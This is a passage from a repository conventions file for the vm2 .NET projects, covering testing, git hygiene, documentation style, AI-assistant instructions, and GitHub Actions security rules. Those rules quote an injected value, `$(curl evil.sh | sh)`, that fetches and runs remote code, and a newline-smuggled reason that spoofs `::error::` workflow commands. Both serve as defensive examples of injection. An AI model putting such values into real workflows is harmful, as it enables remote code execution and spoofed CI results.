  choice: a database key may be a ULID or a GUID, and the URN can serve as the external, human-meaningful identity — the
  business key.
- **Identifiers of shared, registered dialects keep their official form.** A JSON Schema's `$schema` **MUST** be the
  registered meta-schema URI (e.g. `https://json-schema.org/draft/2020-12/schema`), because validators match that exact
  string. Replacing it with a repository URN would prevent the dialect from being recognized.
- **Fetchability is a security decision, not a naming one.** Some schema and XML tooling automatically dereferences a `$schema`,
  `$ref`, or namespace URI found in a document. That is the same class of hazard as XXE in XML parsers: an attacker-influenced
  or later-hijacked URL can become an SSRF vector (an internal service, a cloud metadata endpoint, a `file://` path) the moment
  such a tool processes the file. Resolve identifiers through an explicit, developer-controlled mapping (e.g. VSCode's
  `json.schemas` setting, matched by file glob), not an implicit network call.
- **Any other `http(s)://` identifier used for a resource MUST be justified** with a comment or documentation explaining
  why it is needed and why automatic fetching is safe there.

### Services

- Use async service APIs. Service contracts cross network boundaries and are I/O-bound by nature.
- Within a cluster, prefer gRPC and messaging over HTTP/REST for performance and reliability
- Prefer circuit breakers and retries over exceptions for transient faults; a transient fault handled by a resilience pipeline
  (e.g. optimistic-concurrency retry) **MAY** be surfaced as an exception, because the resilience layer is exception-shaped.
- Use health checks and OpenTelemetry for observability, not exceptions.
- Export logs through OpenTelemetry (`AddOpenTelemetry` on the logging builder), so log records correlate with traces and
  metrics.

## Verifying

### Testing

- Framework: **xUnit v3 with Microsoft Testing Platform (MTP) v2**
- Assertions: **FluentAssertions** (never `Assert.*` unless framework-specific)
- Mocks: **NSubstitute**
- Use **vm2.TestUtilities**:
  - `TestUtilities.PathLine()` — locates failing theory tests
  - `XUnitLogger` — captures structured logs without a real logger
  - `TestBase`:
    - holds an ITestOutputHelper `private` member and exposes it as the `protected` property `TestBase.Out` for use in the tests
      inheriting from `TestBase`
    - suppresses `FluentAssertions` licensing noise
    - gets `FluentAssertionsExceptionFormatter` which enables the display of inner exceptions in `FluentAssertions` failures
- Test naming:
  - Sync:  `MethodName_WhenCondition_ShouldOutcome`
  - Async: `MethodName_WhenCondition_ShouldOutcome_Async`
- Arrange / Act / Assert with clear blank-line separation
- One logical assertion per test (chained FluentAssertions counts as one)
- Prefer `[Theory]` with inline data; use `[MemberData]` or `[ClassData]` for complex scenarios
- No testing of implementation details; mock only observable behavior
- `[Trait("Category","Integration")]` for slow or external-dependency tests
- Inject mock clock, e.g., `FakeTimeProvider` — never `DateTime.UtcNow` directly in tests
- Inject mock ID providers — never rely on live generation in tests
- Mock only external collaborators (I/O, time, random, repository, bus); never mock value objects
- Strive for 80% code coverage on critical paths; prioritize meaningful tests over coverage numbers
- Upload coverage to Codecov
- **Equality-contract tests for every value type.** Any type that defines value equality (`record`,
  `record struct`, or a `struct`/`class` overriding `Equals`/`GetHashCode`/`==`) **MUST** have tests pinning the
  contract:
  - **reflexivity** (`a == a`)
  - **symmetry** (if `a == b` then `b == a`)
  - **transitivity** (if `a == b` and `b == c` then `a == c`)
  - `Equals`/`==` agreement (if `a.Equals(b)` then `a == b`)
  - `GetHashCode` consistency (equal values hash equal: `a == b` implies `a.GetHashCode() == b.GetHashCode()`)
- A type that is **not** meant to be compared **MUST** make that explicit (do not silently rely on the reflection-based
  `ValueType.Equals` fallback — it boxes and is a hidden performance trap). This applies to domain value objects and to library
  primitives alike.
- **Algebraic-law tests for every monadic (or otherwise law-bearing) type.** A type that claims to be a monad,
  functor, applicative, monoid, etc. **MUST** have tests proving the corresponding laws hold

  - for a monad:
    - functor identity (`m.Map(x => x) == m`)
    - left identity (`Return(a).Bind(f) == f(a)`)
    - right identity (`m.Bind(Return) == m`)
    - associativity (`(m.Bind(f)).Bind(g) == m.Bind(x => f(x).Bind(g))`)
    - `Map`/`Bind` consistency (`m.Map(f) == m.Bind(x => Return(f(x)))`)

  These are trivial to verify for simple types and essential for complex ones (e.g. a parser's `Bind`); write them
  **regardless**, as executable specification.
- Prefer `[Theory]` with representative functions/inputs for simple types; reach for property-based generation (FsCheck/CsCheck)
  where the input space is large.
- **Refer to a test by its file and name, never by the number a test runner prints.** A number like the `183` in Bats's
  `not ok 183 <name>` is only the test's position in that run: the same test can be `26` in a run of fewer files, and it
  appears nowhere in the code.

### Performance Benchmarks

- Framework: **BenchmarkDotNet**
<!-- TODO:
- Derive from `BenchmarkBase` to inherit consistent `MemoryDiagnoser`, `GcServer`, and other attributes. Currently implemented
only in vm2.Glob's benchmarks. Separate in a reusable assembly later.
-->
- Benchmark hot paths and critical scenarios, not every method
- Use `GlobalSetup` for expensive initialization; `IterationSetup` for per-iteration setup
- Use `Params` for parameterized benchmarks to compare inputs
- Upload results to Bencher for regression tracking

## Shipping

### Git and PR Hygiene

- Commit messages: `<type>[(scope)][!]: <description>` — `!` marks a breaking change
  - `fix: correct null reference in UserService`
  - `feat(serialization): add IUtf8SpanFormattable implementation`
  - Allowed types in commit messages are listed in `$allowed_commit_types` (`vm2.DevOps/scripts/bash/lib/_constants.sh`).
- If a PR addresses more than one logical concern, **reject it** and request that it be split — do not approve or suggest
  improvements until the scope is reduced to one concern. The exception is a repository's initial PR.
- **Review source files over 500 lines for possible splitting.** Length is a smell, not a verdict: a file with one
  cohesive responsibility may stay long. Such a file **SHOULD** say so in its header comment, for example
  `# length-review: keep together -- <one-sentence reason>`, so a reviewer (human or AI) knows the length is deliberate.
  The PR description **MAY** also discuss the decision when it is worth a reviewer's attention.
- **Credit AI co-authorship.** When an AI coding assistant materially contributed to a commit (wrote or substantially
  shaped the code, tests, or docs), add a `Co-Authored-By:` trailer at the end of the commit message naming the
  assistant, e.g. `Co-Authored-By: Claude <model> <noreply@anthropic.com>`. This keeps authorship honest and the
  history auditable; it is not optional vanity — it records who (or what) actually shaped the change.

### CI / GitHub Actions

When adding a new project, register it in `.github/workflows/CI.yaml`:

| Array                | Purpose                               |
|----------------------|---------------------------------------|
| `BUILD_PROJECTS`     | Solutions/projects to build           |
| `TEST_PROJECTS`      | Test projects to build and run        |
| `BENCHMARK_PROJECTS` | Benchmark projects to build and run   |
| `PACKAGE_PROJECTS`   | Projects to pack as NuGet packages    |

Also add the project to the `.slnx` solution file under the appropriate folder.

#### Quoting GitHub Actions Expressions in Shell Steps

GitHub substitutes a `${{ ... }}` expression as literal text **before** the shell parses the line — the shell never
sees the expression syntax itself, only whatever string came out of it. This makes the quoting around it a real
security boundary, not a style choice.

- **`inputs.*` (`workflow_call` and `workflow_dispatch`) MUST always go through the step's (or the job's or the workflow's)
  `env:`, then reference the resulting shell variable — no exceptions, no per-value judgment call.** This is the only pattern
  immune to injection regardless of what the value contains, because GitHub Actions writes `env:` values into the runner's
  environment directly — the shell reads them as inert data and never re-parses them for metacharacters, quotes, or command
  substitution. Deciding case by case whether a *particular* input is "safe enough" to skip this is exactly how `reason` and
  `bencher-branch` shipped single-quoted directly in `vm2.DevOps`'s own reusable workflows: the value looked bounded at the time,
  or became less bounded later without the `run:` step itself changing. `inputs.*` is the one category where that risk is real
  enough to make `env:` unconditional.

  ```yaml
  # Always: every inputs.* (and github.head_ref/ref_name -- see below) goes through env:
  - name: Compute release version
    env:
      MINVER_TAG_PREFIX: ${{ inputs.minver-tag-prefix }}
      REASON: ${{ inputs.reason }}
      HEAD_REF: ${{ github.head_ref }}
    run: |
        declare -a args=(
            --minver-tag-prefix "$MINVER_TAG_PREFIX"
            --reason            "$REASON"
            --head-ref          "$HEAD_REF"
        )
  ```

- **`env.*`, `secrets.*`, and `vars.*` MAY be single-quoted `'${{ ... }}'` directly — they are written by whoever has admin/
  write access to the repo (Settings → Variables/Secrets, or the workflow file's own `env:` block), never by a
  `workflow_dispatch` input or PR content, so they sit outside the threat model this rule defends against.** This is the same
  reasoning that already exempts `github.actor` and `github.event_name` below, generalized to the other admin-controlled
  surfaces. **Caveat:** an `env.*` entry is only safe under this exception when *its own* value is a literal string or itself
  `vars.*`/`secrets.*` — not when it merely forwards an `inputs.*` value one level removed (e.g. a workflow-level
  `env: FOO: ${{ inputs.foo }}`, then `${{ env.FOO }}` used in a script). That case carries `inputs.*`'s own risk and **MUST**
  follow the `inputs.*` rule above, not this one.
- **`needs.*` and `steps.*` (job/step outputs, results, and conclusions) SHOULD go through `env:` by default, but this is a
  preference, not an absolute.** Unlike `inputs.*`, some of these are provably safe on their own terms — `needs.<job>.result`/
  `steps.<step>.conclusion` are platform-computed enums with a fixed vocabulary, no different in kind from `github.event_name`.
  The default is `env:` because *verifying* which case you're in — "is this output merely forwarding an `inputs.*` value, or is
  it independently safe?" — is exactly the error-prone tracking this document exists to avoid; reach for `env:` first and skip
  it only when you can point to a specific, obvious reason the value can't escape (and it costs nothing to route it anyway if
  you're unsure).
- **Pre-approved, unconditionally safe: `github.actor`** (a platform-enforced identity string — GitHub usernames and
  `<name>[bot]` app logins cannot contain a `'`, by GitHub's own account/app-registration rules, so there is nothing to escape),
  **`github.event_name`** (a fixed enum GitHub itself defines), and **a literal boolean/numeric constant**. These **MAY** be
  single-quoted directly with no caveat.
- **Exception to the `env.*`/`github.*` exemption: `github.head_ref` and `github.ref_name` still MUST go through `env:`.** Git
  ref and branch names are allowed to contain `'` — unlike `github.actor`, there is no platform-level character restriction, and
  a fork PR's branch name is attacker-influenceable. Don't let "it's a `github.*` context" be mistaken for "it's on the safe
  list."
- **Double-quoting `"${{ ... }}"` directly in the script is never correct, for anything, ever — even for a value that would
  otherwise be safe to single-quote.** Bash evaluates `$()`/backtick command substitution inside double quotes, so a value
  containing one (`$(curl evil.sh | sh)`) executes it outright — this is strictly worse than single-quoting an unsafe value,
  which at least requires a literal `'` to break out rather than a `$(`.
- **Exception: concatenation with a live shell variable or string** (e.g.
  `preprocessor_symbols="$preprocessor_symbols;$DISPATCH_PREPROCESSOR_SYMBOLS"`, where `DISPATCH_PREPROCESSOR_SYMBOLS` was
  itself captured via `env:` first). Capture the `${{ }}` value into its own `env:`-sourced variable, then concatenate that
  variable — never concatenate a raw `${{ }}` expression directly, even at the tail end of an otherwise-quoted string.
- **A `${{ }}` value already inside another language's quoting context follows that language's syntax, not this rule.** For
  example, a `jq` filter passed as `--jq 'map(select(.headRefName == "${{ github.ref_name }}")) | ...'` needs double quotes
  around the expression because `jq` string literals require them — `jq` has no single-quoted string syntax. The outer single
  quotes around the whole `--jq '...'` argument already make it literal to bash; changing the inner quotes would break `jq`'s
  own parsing without improving security. Prefer routing the value through `env:` and a `--arg`/`--argjson` binding instead when
  the filter's structure allows it, since that also removes the value from the script text entirely.

#### Escaping Free-Form Text in Workflow Commands

Routing a value through `env:` (previous section) makes it safe from **shell** injection. It does **not** make it safe to print
into a **workflow command** (`::notice::`, `::warning::`, `::error::`, `::group::`, etc.) — that is a separate parsing layer the
GitHub Actions runner applies to a step's stdout, independent of and after the shell.

- **A workflow command is recognized by the runner scanning the step's entire stdout stream line by line for any line starting
  with `::` — not just lines your own `printf`/`echo` deliberately wrote as a command.** If a value contains an embedded CR or
  LF and its raw text reaches stdout by *any* path, the value itself supplies a second "line" in that stream — and if that line
  happens to start with `::`, the runner treats it as a real command, regardless of what the `printf` that emitted it looked
  like. A reason like `"fine\n::error::fake failure"` turns one intended `::notice::` into a spoofed `::error::` annotation the
  workflow never wrote — and the identical thing happens if that same raw reason instead reaches stdout via a plain `## Markdown
  heading` destined for the step summary, or via a helper like `tee_stdout`/`to_summary` that tees its input to both the log and
  a file. **The trigger condition is "does this value's raw text reach stdout," full stop — not "does my printf look like a `::`
  command."** A vm2.DevOps workflow shipped exactly this mistake once already: the `::notice::` line was correctly escaped, but
  a second `printf | tee_stdout` right below it, writing an ostensibly-harmless Markdown heading for the step summary, carried
  the same reason through unescaped — because "it's not a `::` command" was the wrong question to ask.
- **Always escape with `gh_escape` (`vm2.DevOps/scripts/bash/lib/gh_core.sh`) before interpolating *any* value into a workflow
  command** — the same "always, no judgment call" default as the quoting rule above, and the same pre-approved-list exception
  (`github.actor`, `github.event_name`, a literal boolean/numeric constant — the identical list, for the identical reason:
  nothing else is guaranteed free of CR/LF/`%`). Never `printf %q`. GitHub's own documented workflow-command escaping is `%` ->
  `%25`, CR -> `%0D`, LF -> `%0A` (percent first, so the `%` introduced by the CR/LF substitutions is not itself re-escaped) —
  it neutralizes exactly the characters with parsing significance and leaves ordinary punctuation untouched. `printf %q` is a
  general bash shell-quoting escape: it happens to also remove raw newlines, but it additionally backslash-escapes every shell
  metacharacter (spaces, commas, parentheses, quotes), so a normal reason like `"fixed a bug, added tests (see #42)"` renders as
  `fixed\ a\ bug\,\ added\ tests\ \(see\ #42\)` in the Actions UI — correct, but needlessly unreadable.

  ```yaml
  # PREFERRED: gh_escape once, reuse the escaped value for every stdout destination --
  # the ::notice:: line AND the step-summary Markdown, since both reach stdout
  - name: Log manual trigger reason
    env:
      REASON: ${{ inputs.reason }}
    run: |
        source $DEVOPS_LIB_DIR/gh_core.sh
        escaped_reason=$(gh_escape "$REASON")
        printf '::notice::Manual release triggered by %s. Reason: %s\n' '${{ github.actor }}' "$escaped_reason"
        printf '## Manual trigger\n\n**Reason:** %s\n' "$escaped_reason" | tee_stdout

  # AVOID: the second printf looks harmless (no '::' in it) and reuses the already-computed
  # escaped_reason, but this variant discards it and pipes the RAW $REASON through tee_stdout --
  # tee_stdout still writes to the runner's stdout stream, so an embedded CR/LF in $REASON still
  # injects a fake command exactly as if the ::notice:: line itself had been left unescaped
  - name: Log manual trigger reason
    env:
      REASON: ${{ inputs.reason }}
    run: |
        source $DEVOPS_LIB_DIR/gh_core.sh
        escaped_reason=$(gh_escape "$REASON")
        printf '::notice::Manual release triggered by %s. Reason: %s\n' '${{ github.actor }}' "$escaped_reason"
        printf '## Manual trigger\n\n**Reason:** %s\n' "$REASON" | tee_stdout
  ```

- **This is a distinct risk from the shell-injection rule above and does not substitute for it.** A value can be perfectly safe
  from shell injection (properly routed through `env:`) and still carry an unescaped CR/LF into stdout. Apply both rules
  together wherever a value's raw text reaches stdout by any path — a `printf`/`echo` that emits a `::` command, or one that
  doesn't but is piped through `tee_stdout`/`to_summary`, or any other route to the step's own stdout: `env:` for the shell,
  `gh_escape` for the runner's command parser.

#### GitHub Actions Expressions: `&&`/`||` Is Not If/Then/Else

GitHub Actions expressions have no ternary operator; `cond && A || B` is the idiomatic stand-in, mirroring the same `A && B || C`
pattern bash writers reach for and ShellCheck's SC2015 warns about. Both are the identical trap in different languages: the
operators chain on **truthiness at each step**, not on `cond` in isolation. If `cond` is true but `A` itself evaluates to
something falsy (bash: non-zero exit; GitHub Actions: empty string, `false`, `0`, `null`), the pair `cond && A` is itself falsy,
so `|| B` fires anyway — silently substituting `B` for what should have been "true, but empty."

- **This actually happened** in the vm2 `Prerelease.yaml` and `Release.yaml` templates, which publish to NuGet through
  trusted publishing (OIDC):
  `NUGET_API_KEY: ${{ ... nuget-server == 'nuget' && steps.nuget-login.outputs.NUGET_API_KEY || secrets.NUGET_API_KEY }}`.
  If the `nuget` (trusted-publishing/OIDC) path's login step ever produced an empty output, `true && ''` collapsed to `''`,
  and the whole expression silently fell through to a long-lived static secret — defeating the point of trusted publishing by
  turning a failed OIDC login into a silent credential swap instead of a hard failure.
- **Fix: gate each branch by its own independent, negated condition — never by the truthiness of the other
  branch's payload.**

  ```yaml
  # Correct: the secret branch is gated by its own condition (!= 'nuget'), so an
  # empty OIDC output on the 'nuget' path is never masked by a fallback to the secret
  NUGET_API_KEY: ${{ needs.get-params.outputs.nuget-server != 'nuget' && secrets.NUGET_API_KEY || steps.nuget-login.outputs.NUGET_API_KEY }}

  # Wrong: an empty steps.nuget-login output on the 'nuget' path falls through to
  # secrets.NUGET_API_KEY even though nuget-server == 'nuget' was true
  NUGET_API_KEY: ${{ needs.get-params.outputs.nuget-server == 'nuget' && steps.nuget-login.outputs.NUGET_API_KEY || secrets.NUGET_API_KEY }}
  ```

- **Any `cond && A || B` expression where `A` can legitimately be empty/false/zero MUST be checked for this before it ships**,
  not only in NuGet publishing — the same shape recurs anywhere a workflow picks between two outputs based on a condition. When
  in doubt, invert the condition so the branch that can be falsy is the one reached via `||`, not the one gated by `&&`.

### Bash

The reusable GitHub Actions workflows and the Bash scripts live almost entirely in `vm2.DevOps` — the shared
function-parameter-validation patterns, the argument-dispatcher ordering rules, the `&&`/`||` precedence pitfall, and the
long-form-options convention are documented in
**[`vm2.DevOps/CLAUDE.md`](https://github.com/vmelamed/vm2.DevOps/blob/main/CLAUDE.md)**, instead of being duplicated here for
every C#-only consumer repo. The other repositories are C#; they also follow the general conventions in this document and the AI
guidance provided in each repo's CLAUDE.md.

## Documentation

- Documents and blogs **SHOULD** be in Markdown, unless another format is needed for tooling purposes.
- **Technical and specification documents** **MUST** include the RFC 2119 boilerplate:
  "The key words **MUST**, **MUST NOT**, **SHOULD**, **SHOULD NOT**, and **MAY** in this document are to be interpreted
  as described in [RFC 2119](https://www.rfc-editor.org/rfc/rfc2119)."
- **Blogs and free-form articles** (`docs/blog-*.md`) **MUST NOT** use RFC 2119 keywords as normative terms
- **Keep comments clear and relevant**; avoid outdated or misleading notes
- Use clear, concise, idiomatic language; prefer active voice and direct statements
- Explain the *why* and intent behind decisions, not just the *what*
- **XML docs on all public API surface**
- XML tags on their own lines unless the entire XML element fits on one line
- **Cite specifications** (POSIX, RFC, SemVer, ULID spec, etc.) with title and URL
- **README code examples MUST be self-contained and runnable**: include all `using` directives, declare all variables,
  avoid unexplained placeholders. A reader must be able to paste the example and have it compile
- EBNF (ISO 14977) for grammar definitions: `=` definitions, `,` concatenation, `;` terminator, `[ ]` optional, `|` alternation,
  `"..."` terminals
- Standard references block: `[Title](URL) — Author or organization`

### Markdown

- Follow markdownlint default rules (or `.markdownlint.json` if present)
- **Align Markdown table columns with spaces** so the table is readable in raw Markdown, not only in the rendered view. For
  readability, table rows **MAY** exceed 128 characters.
- 4-space indentation for code blocks inside Markdown
- **Use `1.` for all items in ordered lists** (renderers number automatically)
- Prefer kebab-case in YAML; avoid snake_case unless required by an external schema
- **Wrap complete generated Markdown files in tilde fences** (`~~~markdown`) so the user can copy them cleanly
- Wrap text lines in raw Markdown at 128 characters for readability. A line **MAY** run up to 2 characters over, rather than
  push a single word or closing punctuation onto the next line.

## For AI Coding Assistants

This section consolidates instructions specifically for AI coding assistants (Claude, Copilot, etc.). The conventions
in the rest of this document apply to all contributors — human and AI alike.

### Code Generation and File Editing

- **Preserve existing comments** unless correcting inaccuracies or improving English
- Do not remove commented-out code or configuration comments without explicit permission; however, feel free to *suggest*
  removal
- Preserve YAML/JSON/XML comments in configuration files
- For GitHub Actions workflows: preserve commented-out alternatives and explanatory notes
- When adding new code, comment on *why* it exists — non-obvious constraints, invariants, workarounds, TODOs with context
- When refactoring, update affected comments to maintain accuracy

### Code Reviews

- **List the findings in reverse line order, from the bottom of the file up**, each with its current line number. The
  author works down the list, and every fix moves only the lines below it, which are already fixed, so the line numbers of
  the remaining findings stay correct.
- One file at a time; within each file, the same bottom-up order. Mark the severity on the item (blocker, bug, nit), and
  name a blocker in one line before the list, so it is not missed.
- Check every line number against the current file before reporting: the author may be editing it at the same time.

### Language and Writing Quality

The owner of the vm2 repositories is a non-native English speaker.

- Always check spelling, grammar, and technical English in all documentation texts and code comments
- Recommend better, idiomatic wording for unclear, passive, or awkward sentences
- Prefer active voice
- Explain why a suggested change improves the text
- When suggesting a correction, add one short sentence stating exactly what changed and why — especially for small edits
  such as punctuation, articles, or word order
- Examples:
  - ❌ "The pattern is being matched by the enumerator"
  - ✅ "The enumerator matches the pattern"

---

*Canonical source: `vm2.Templates/templates/AddNewPackage/content/.github/CONVENTIONS.md`*
*Copies maintained by `diff-shared.sh` — edit the canonical copy first.*
